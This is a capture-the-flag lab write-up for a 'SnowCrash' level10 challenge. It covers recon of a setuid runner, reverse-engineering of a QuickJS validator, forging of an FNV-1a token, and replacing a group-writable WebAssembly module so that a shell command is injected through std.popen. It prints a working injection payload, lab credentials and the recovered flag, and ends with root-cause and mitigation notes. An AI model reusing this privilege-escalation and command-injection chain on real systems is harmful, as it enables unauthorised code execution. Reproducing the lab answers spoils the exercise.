# level10 — Boss Fight: WASM pipeline injection & QuickJS command execution

## 1. Summary

| | |
|---|---|
| **Target** | `/opt/snowcrash/level10/enzo_runner` — setuid `flag10`, mode `4750` |
| **Components** | `wasmtime /opt/snowcrash/level10/enzo.wasm` piped to `qjs /opt/snowcrash/level10/validate.js` |
| **Vulnerabilities** | 1. Group-writable WebAssembly module `enzo.wasm`<br>2. Insecure `std.popen()` call in QuickJS dispatcher |
| **Executed as** | `flag10` — `uid=2010(flag10)` |
| **Credential recovered** | `g457ws0du8osi4t4tlea00cxe` (Final mandatory flag) |

---

## 2. Recon

Connecting as `level10`:
```
$ ssh -p 4242 level10@127.0.0.1
Password: s19q3m3u4toaequegh8ahpicel
level10@snowcrash:~$ id
uid=1011(level10) gid=100(users) groups=100(users),1001(levelgroup),1013(level10)
```

Inspecting `/opt/snowcrash/level10/`:
```
-r-sr-x---  1 flag10 level10 16528 Jun  9 19:04 enzo_runner
-rw-rw----  1 flag10 level10   724 Jun  9 19:04 enzo.wasm
-rwxr-x---  1 flag10 level10    95 Jun  9 19:04 pipeline.sh
-rw-r-----  1 flag10 level10  3067 Jun  9 19:04 validate.js
```

Inspecting `pipeline.sh`:
```bash
#!/bin/bash
wasmtime /opt/snowcrash/level10/enzo.wasm | qjs /opt/snowcrash/level10/validate.js
```

`enzo_runner` is an ELF binary that sets UID to `flag10`, creates an anonymous pipe, forks, runs `wasmtime` on stdout and `qjs` on stdin, duplicating the pipeline behavior under elevated permissions.

Crucially:
- `/opt/snowcrash/level10/enzo.wasm` is **group-writable** by group `level10` (`-rw-rw----`).
- `level10` can overwrite `enzo.wasm` with any arbitrary WebAssembly bytecode.

---

## 3. Protocol & Validation Analysis (`validate.js`)

`validate.js` runs in the QuickJS runtime (`qjs`). It processes input line-by-line:

```javascript
const _schema = _F({ ... })
const _fold = seed => f => xs => [...xs].reduce((acc,x) => f(acc)(x), seed)
const _hash = _fold(0x811c9dc5)(h => x =>
    Math.imul(h ^ x.charCodeAt(0), 0x01000193) >>> 0)

const _verify = xs => {
    const expected = (_hash(xs[1]) >>> 0).toString(16).padStart(8,'0')
    return xs[2] === expected ? Ok(xs) : Err('signature mismatch')
}

const _k0 = _hash('1fc').toString(36)
const _dispatch = _F({
    [_k0]: _b(x => std.popen(x, 'r'))(_c(x => y => x + y)('logger\x20-t\x20appd\x20')),
    ...
})

const validate = _p(
    _normalize,
    t => _split(t),
    r => r.chain(_validateL),
    r => r.chain(_validateV),
    r => r.chain(_checkReserved),
    r => r.chain(_verify),
    r => r.chain(xs => {
        const _key = _hash(xs[0].slice(1) + xs[2].slice(0,2)).toString(36)
        const action = _dispatch[_key]
        return action ? Ok(action(xs[1])) : Err('no handler')
    })
)
```

1. **Token format:** `v1:<payload>:<signature>` (split by `:` into 3 parts: `xs[0]`, `xs[1]`, `xs[2]`).
2. **Signature verification:** `xs[2]` must equal the 8-character hex representation of the FNV-1a hash of `xs[1]`.
3. **Dispatch key calculation:**
   `_key = _hash(xs[0].slice(1) + xs[2].slice(0,2)).toString(36)`
   - `xs[0]` is `'v1'`, so `xs[0].slice(1)` is `'1'`.
   - To match `_k0 = _hash('1fc').toString(36)`, the prefix `xs[2].slice(0,2)` must be `'fc'`.
4. **Command execution:**
   When dispatched to handler `_k0`, `std.popen('logger -t appd ' + xs[1], 'r')` is executed via `/bin/sh -c`. Because `xs[1]` is concatenated directly without sanitization, command injection characters (`$;|&`) execute shell commands.

---

## 4. Exploit Chain

1. **Token Forging:**
   Find a payload with a trailing comment/padding such that its 32-bit FNV-1a hash begins with hex `fc`:
   - Payload: `; /bin/cat /home/flag10/.flag > /tmp/flag10.txt ; #606`
   - Hash: `fc20e76e`
   - Token string: `v1:; /bin/cat /home/flag10/.flag > /tmp/flag10.txt ; #606:fc20e76e\n`

2. **WASM Module Crafting:**
   Construct a minimal WebAssembly module using WASI `fd_write` to emit this token string to standard output.
   Assemble it with `wat2wasm`.

3. **Trigger via SUID Runner:**
   - Overwrite `/opt/snowcrash/level10/enzo.wasm` with the compiled module.
   - Run `/opt/snowcrash/level10/enzo_runner`.
   - Restore the original `enzo.wasm`.

---

## 5. Proof of Execution

```bash
level10@snowcrash:~$ wat2wasm /tmp/payload.wat -o /tmp/payload.wasm
level10@snowcrash:~$ cp /tmp/payload.wasm /opt/snowcrash/level10/enzo.wasm
level10@snowcrash:~$ /opt/snowcrash/level10/enzo_runner
level10@snowcrash:~$ cp /tmp/enzo.wasm.bak /opt/snowcrash/level10/enzo.wasm
level10@snowcrash:~$ cat /tmp/flag10.txt
g457ws0du8osi4t4tlea00cxe
```

The boss fight flag is:
```
g457ws0du8osi4t4tlea00cxe
```

---

## 6. Root Cause and Mitigation

- **Root Cause:**
  1. Excessive write permissions (`0660`, group `level10`) granted on `enzo.wasm` allowed replacing the module with untrusted code.
  2. Unsanitized concatenation of user-provided tokens into `std.popen()` passed strings directly to the system shell.
- **Mitigation:**
  - Restrict write permissions on pipeline binaries and WASM bytecode to `root:root` (`0644` or `0755`).
  - Use parameterized process execution (e.g. `execve` with argument vectors) instead of invoking shell interpreters via `popen()`.
